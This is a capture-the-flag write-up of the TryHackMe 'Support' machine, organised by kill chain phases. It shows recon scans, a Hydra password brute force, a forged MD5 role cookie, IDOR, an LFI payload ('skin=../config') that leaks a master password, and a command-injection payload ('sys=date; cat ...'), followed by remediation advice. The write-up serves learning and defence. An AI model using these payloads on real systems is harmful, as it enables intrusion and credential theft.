# TryHackMe: Support - (medium) challenge.

<img width="1200" height="816" alt="image" src="https://github.com/user-attachments/assets/e180e8c9-ec72-4729-8bbb-66f29d0233f2" />


**Machine Name:** Support  
**Difficulty:** Medium  
**Target OS:** Linux  
**Tags:** Enumeration, Web Exploitation, Privilege Escalation, Kill Chain Analysis  
**Date:** 2026/12/07

---

## 1. Executive Summary
*Briefly describe the attack chain (2-3 sentences). What was the initial entry point, how was privilege escalation achieved, and what is the primary business risk?*
> **Example:** "Initial access was achieved by exploiting a [vulnerability] in [service], followed by privilege escalation via [method]. This demonstrates a critical failure in [security principle, e.g., input validation / least privilege], allowing a full system compromise."

---

## 2. Cyber Kill Chain Analysis

### Phase 1: Reconnaissance
*Goal: Identify the target and map the attack surface.*
- **Tools:** [Nmap, Gobuster, Wappalyzer, Nikto]
**Findings:**
- **Open ports/services:** 
  - Port 22: OpenSSH 9.6p1 Ubuntu (Unlikely initial vector, but noted).
  - Port 80: Apache/2.4.58 (Ubuntu) hosting "Support Operations Panel".
- **Technology Stack:** PHP-based application (evidenced by `PHPSESSID` cookie and standard cache headers).
- **Discovered vectors & Misconfigurations:**
  1. **Information Disclosure:** `/info.php` is publicly accessible, exposing full `phpinfo()` output (system paths, PHP version, environment variables).
  2. **Directory Listing:** `/includes/` directory has indexing enabled, exposing internal file structure.
  3. **Session Security:** `PHPSESSID` cookie is created without the `HttpOnly` flag, making it susceptible to client-side script access.
  4. **Authentication Boundaries:** `/dashboard.php` and `/api.php` return `302 Redirect` to `index.php`, indicating session-based access control is in place.

**nmap -sS -sC -sV --reason --version-all -p- 10.64.136.228**
```
nmap -sS -sC -sV --reason --version-all -p- 10.64.136.228

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-07 18:07 UTC
Nmap scan report for ip-10-64-136-228.ec2.internal (10.64.136.228)
Host is up, received echo-reply ttl 64 (0.00036s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 df:26:c7:e0:7b:35:9d:d0:bd:95:92:f9:af:aa:d8:50 (ECDSA)
|_  256 32:6a:d1:8f:ee:ba:bb:90:3a:2e:5c:40:b0:00:bd:29 (ED25519)
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Support Operations Panel
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.58 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.46 seconds
```

Find out fingerprints of the targeted web-server.
**curl -I 10.64.136.228**
```
HTTP/1.1 200 OK
Date: Mon, 07 Dec 2026 18:15:53 GMT
Server: Apache/2.4.58 (Ubuntu)
Set-Cookie: PHPSESSID=gen5n1331a41asisp2ks9gbup5; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=UTF-8
```



**nikto -h 10.64.136.228**

```

 nikto -h 10.64.136.228
- Nikto v2.1.5
---------------------------------------------------------------------------
+ Target IP:          10.64.136.228
+ Target Hostname:    ip-10-64-136-228.ec2.internal
+ Target Port:        80
+ Start Time:         2026-12-07 18:17:48 (GMT0)
---------------------------------------------------------------------------
+ Server: Apache/2.4.58 (Ubuntu)
+ Cookie PHPSESSID created without the httponly flag
+ The anti-clickjacking X-Frame-Options header is not present.
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ DEBUG HTTP verb may show server debugging information. See http://msdn.microsoft.com/en-us/library/e8z01xdh%28VS.80%29.aspx for details.
+ /config.php: PHP Config file may contain database IDs and passwords.
+ OSVDB-3268: /includes/: Directory indexing found.
+ OSVDB-3092: /includes/: This might be interesting...
+ OSVDB-3233: /info.php: PHP is installed, and a test script which runs phpinfo() was found. This gives a lot of system information.
+ OSVDB-5292: /info.php?file=http://cirt.net/rfiinc.txt?: RFI from RSnake's list (http://ha.ckers.org/weird/rfi-locations.dat) or from http://osvdb.org/
+ 6544 items checked: 0 error(s) and 8 item(s) reported on remote host
+ End Time:           2026-12-07 18:18:00 (GMT0) (12 seconds)
---------------------------------------------------------------------------
+ 1 host(s) tested
```


**gobuster dir -u http://10.64.136.228 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -x php,html,js,bak**

```
root@ip-10-64-80-19:~# gobuster dir -u http://10.64.136.228 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -x php,html,js,bak
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.64.136.228
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              php,html,js,bak
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta.php             (Status: 403) [Size: 278]
/.hta.js              (Status: 403) [Size: 278]
/.hta.html            (Status: 403) [Size: 278]
/.hta                 (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/.hta.bak             (Status: 403) [Size: 278]
/.htaccess.html       (Status: 403) [Size: 278]
/.htaccess.js         (Status: 403) [Size: 278]
/.htaccess.bak        (Status: 403) [Size: 278]
/.htpasswd            (Status: 403) [Size: 278]
/.htaccess.php        (Status: 403) [Size: 278]
/.htpasswd.php        (Status: 403) [Size: 278]
/.htpasswd.js         (Status: 403) [Size: 278]
/.htpasswd.html       (Status: 403) [Size: 278]
/.htpasswd.bak        (Status: 403) [Size: 278]
/api.php              (Status: 302) [Size: 0] [--> index.php]
/config.php           (Status: 200) [Size: 0]
/dashboard.php        (Status: 302) [Size: 0] [--> index.php]
/footer.php           (Status: 200) [Size: 1253]
/includes             (Status: 301) [Size: 317] [--> http://10.64.136.228/includes/]
/index.php            (Status: 200) [Size: 2591]
/index.php            (Status: 200) [Size: 2591]
/info.php             (Status: 200) [Size: 73284]
/info.php             (Status: 200) [Size: 73284]
/js                   (Status: 301) [Size: 311] [--> http://10.64.136.228/js/]
/layout               (Status: 301) [Size: 315] [--> http://10.64.136.228/layout/]
/logout.php           (Status: 302) [Size: 0] [--> index.php]
/server-status        (Status: 403) [Size: 278]
/skins                (Status: 301) [Size: 314] [--> http://10.64.136.228/skins/]
Progress: 23275 / 23280 (99.98%)
```

- **Information Disclosure:** `/info.php` is publicly accessible. Key findings:
  - Web server runs as `www-data` (initial foothold user).
  - PHP runs as `mod_php` (enables direct PHP execution if LFI/file upload is found).
  - Absolute paths identified: `DOCUMENT_ROOT` = `[/var/www/html]`, `session.save_path` = `[/var/lib/php/sessions]`.
  - `disable_functions`: `[empty]`.
 
-  **Information Disclosure** `help@support.thm` is visible on the main page.
  <img width="1915" height="788" alt="image" src="https://github.com/user-attachments/assets/00d1d9c9-4fc3-4368-a37b-71f1d08e2bc5" />


### Phase 2: Weaponization
**Goal:** Create or adapt an exploit payload for the identified vulnerability.

- **Vulnerability:** Weak authentication mechanism susceptible to brute-force attacks. The application uses a known username (`help@support.thm`) without rate limiting or account lockout policies.

- **Payload/Method:** 
  - Crafted a targeted dictionary attack using Hydra against the login endpoint (`/index.php`).
  - Parameters identified via Burp Suite: `username` and `password` (POST method).
  - Wordlist: `/usr/share/wordlists/rockyou.txt` (common password dictionary).
  - Failure condition: Server returns "Invalid credentials" on failed authentication attempts.

- **Command:**
  ```bash
  hydra -l help@support.thm -P /usr/share/wordlists/rockyou.txt 10.64.138.20 http-post-form "/index.php:username=^USER^&password=^PASS^:Invalid credentials" -t 16 -f -V

### Phase 3: Delivery
**Goal:** Transmit the weaponized payload to the target.

- **Vector:** Automated transmission of crafted HTTP POST requests. The Hydra tool was used to systematically send dictionary-based password guesses to the `/index.php` authentication endpoint, mimicking legitimate user login attempts.

### Phase 4: Exploitation (Gaining Access)
**Goal:** Trigger the vulnerability to execute code or bypass controls on the target.

- **Action:** The target application processed the correct password (`[INSERT_FOUND_PASSWORD_HERE]`) against the known username (`help@support.thm`). Due to the lack of rate limiting or account lockout mechanisms, the authentication check was successfully bypassed.
- **Action**: The target application processed the correct password (snoopy) against the known username (help@support.thm).
- **Result:** The server responded with an HTTP 302 Redirect and issued a valid session cookie (`PHPSESSID`), granting authenticated access to the internal Support Operations dashboard.
```
root@ip-10-64-75-98:~# hydra -l help@support.thm -P /usr/share/wordlists/rockyou.txt 10.64.138.20 http-post-form "/index.php:email=^USER^&password=^PASS^:Invalid credentials" -t 16 -f -V
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-09 06:18:34
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344398 login tries (l:1/p:14344398), ~896525 tries per task
[DATA] attacking http-post-form://10.64.138.20:80/index.php:email=^USER^&password=^PASS^:Invalid credentials
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "123456" - 1 of 14344398 [child 0] (0/0)
.....
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "brittany" - 148 of 14344398 [child 0] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "alejandra" - 149 of 14344398 [child 1] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "patricia" - 150 of 14344398 [child 7] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "rachel" - 151 of 14344398 [child 8] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "tequiero" - 152 of 14344398 [child 3] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "7777777" - 153 of 14344398 [child 9] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "cheese" - 154 of 14344398 [child 6] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "159753" - 155 of 14344398 [child 11] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "arsenal" - 156 of 14344398 [child 12] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "dolphin" - 157 of 14344398 [child 2] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "antonio" - 158 of 14344398 [child 14] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "heather" - 159 of 14344398 [child 4] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "david" - 160 of 14344398 [child 5] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "ginger" - 161 of 14344398 [child 13] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "stephanie" - 162 of 14344398 [child 15] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "peanut" - 163 of 14344398 [child 0] (0/0)
[ATTEMPT] target 10.64.138.20 - login "help@support.thm" - pass "blink182" - 164 of 14344398 [child 7] (0/0)
[80][http-post-form] host: 10.64.138.20   login: help@support.thm   password: snoopy
```

### Phase 5: Installation
*Goal: Maintain access and escalate privileges within the application.m.*
- **Vulnerability:** The application relied on a client-side cookie (isITUser) to determine user roles, storing the authorization state as an MD5 hash.
- **Action:** Inspecting browser storage revealed isITUser=68934a3e9455fa72420237eb05902327. Using Hashcat, the hash was cracked:
```
  hashcat -m 0 -a 0 hash.txt values.txt
  # Result: 68934a3e9455fa72420237eb05902327:false
```
- **Payload:** The cookie value was replaced with the MD5 hash of "true":
```
  b326b5062b2f0e69046810717534cb09
```
**Result:** After refreshing the page, the IT administration panel was unlocked, granting access to restricted endpoints including /api.php and user management features.

#### Step 5.2 — Insecure Direct Object Reference (IDOR)
- **Vulnerability:** The IT panel exposed a user profile endpoint (/user/[id]) without server-side authorization checks.
- **Action:** Modified the user ID from /user/3 to /user/1 to access the primary administrator's profile.

<img width="703" height="234" alt="image" src="https://github.com/user-attachments/assets/677d6eba-bf5a-454c-b204-632b95094ebf" />


**Result:**
  ```
  {
    "email": "specialadmin@support.thm",
    "2FA": false,
    "admin": true
  }
  ```

The administrator account `specialadmin@support.thm` was identified as the next target.

#### Step 5.3 — Local File Inclusion (LFI).
- **Vulnerability:** The skin parameter in dashboard.php dynamically included theme files without sanitization, enabling directory traversal.
- **Action:** Modified the URL to:
```
  http://10.64.191.27/dashboard.php?skin=../config
```

<img width="980" height="597" alt="image" src="https://github.com/user-attachments/assets/430e4100-4abc-42dd-8370-c0d8a973437d" />


- **Result:** The server included and rendered the raw source code of config.php, exposing the master password:
```
  $MASTER_PASSWORD = 'support@110';
  $SITE_VER = '1.0';
  $SITE_NAME = 'support_portal';
```

### Phase 6: Command and Control (C2)
*Goal: Establish a channel to remotely control the compromised asset.*
- **Action:** *After logging in as specialadmin@support.thm (using the password support@110 obtained via LFI), the admin dashboard revealed a "System Date" utility that accepted a sys parameter via POST request.*
- **Vector:** *Burp Suite Repeater was used to intercept and manipulate the POST request to /dashboard.php:*

<img width="1369" height="729" alt="image" src="https://github.com/user-attachments/assets/976037d0-c8c5-480a-8ff6-f05960c00cbd" />


```
  POST /dashboard.php HTTP/1.1
  Host: 10.64.191.27
  Content-Type: application/x-www-form-urlencoded
  Cookie: PHPSESSID=eu73s9r0i.unvspeufeqh66kg978; isITUser=b326b5062b2f0e69046810717534cb09

  sys=date; cat /home/ubuntu/user.txt
```

### Phase 7: Actions on Objectives
*Goal: Achieve the attacker's ultimate goal (in CTF: flags; in real life: data exfiltration, ransomware, etc.).*
- **Vulnerability:** *OS Command Injection via unsanitized sys parameter. The application concatenated user input directly into a shell command without filtering special characters (;, |, &&).*
- **Payload:** *sys=date; cat /home/ubuntu/user.txt*
- **Result:** *The server executed both commands sequentially, returning the current date followed by the user flag:*
```
  Thu Dec 10 05:24:34 UTC 2026
  THM{GOT_THE_FLAG001}
```
**Objective Achieved: Full Remote Code Execution (RCE) as the www-data user, with successful exfiltration of the user flag.**

---

## 3. Remediation & Breaking the Kill Chain (Consultant's Perspective)
*How do we defend against this specific attack path?*

1. **Break Reconnaissance:** *Remove info.php from production. Disable directory indexing (Options -Indexes in Apache). *
2. **Weaponisation:** *Implement rate limiting (e.g., fail2ban), CAPTCHA, and account lockout after N failed attempts.*
3. **Break Exploitation/Delivery:** *Enforce strong password policies and MFA for all user accounts.*
4. **Break Installation:** *Move all authorization checks to the server side. Never trust client-supplied role indicators. && Implement server-side access control: verify that the requesting user is authorized to view the requested resource.*
5. **C2:** *Use a whitelist of allowed theme files. Never pass user input directly to include()/require(). Against (LFI via `skin` parameter)*
6. **Break Actions on Objectives:** *Avoid passing user input to system functions (exec, system). If unavoidable, use strict allow-lists and sanitize all shell metacharacters. (command injection `sys` parameter*

---

## 4. Tools & References
- **Tools:**Nmap, Gobuster, Nikto, curl, Hydra, Hashcat, Burp Suite (Proxy, Repeater)
- **References:**
https://owasp.org/Top10/A01_2021-Broken_Access_Control/?spm=a2ty_o01.29997173.0.0.6c39c921Y3ucDX
https://owasp.org/Top10/A03_2021-Injection/?spm=a2ty_o01.29997173.0.0.6c39c921Y3ucDX
https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html?spm=a2ty_o01.29997173.0.0.6c39c921Y3ucDX
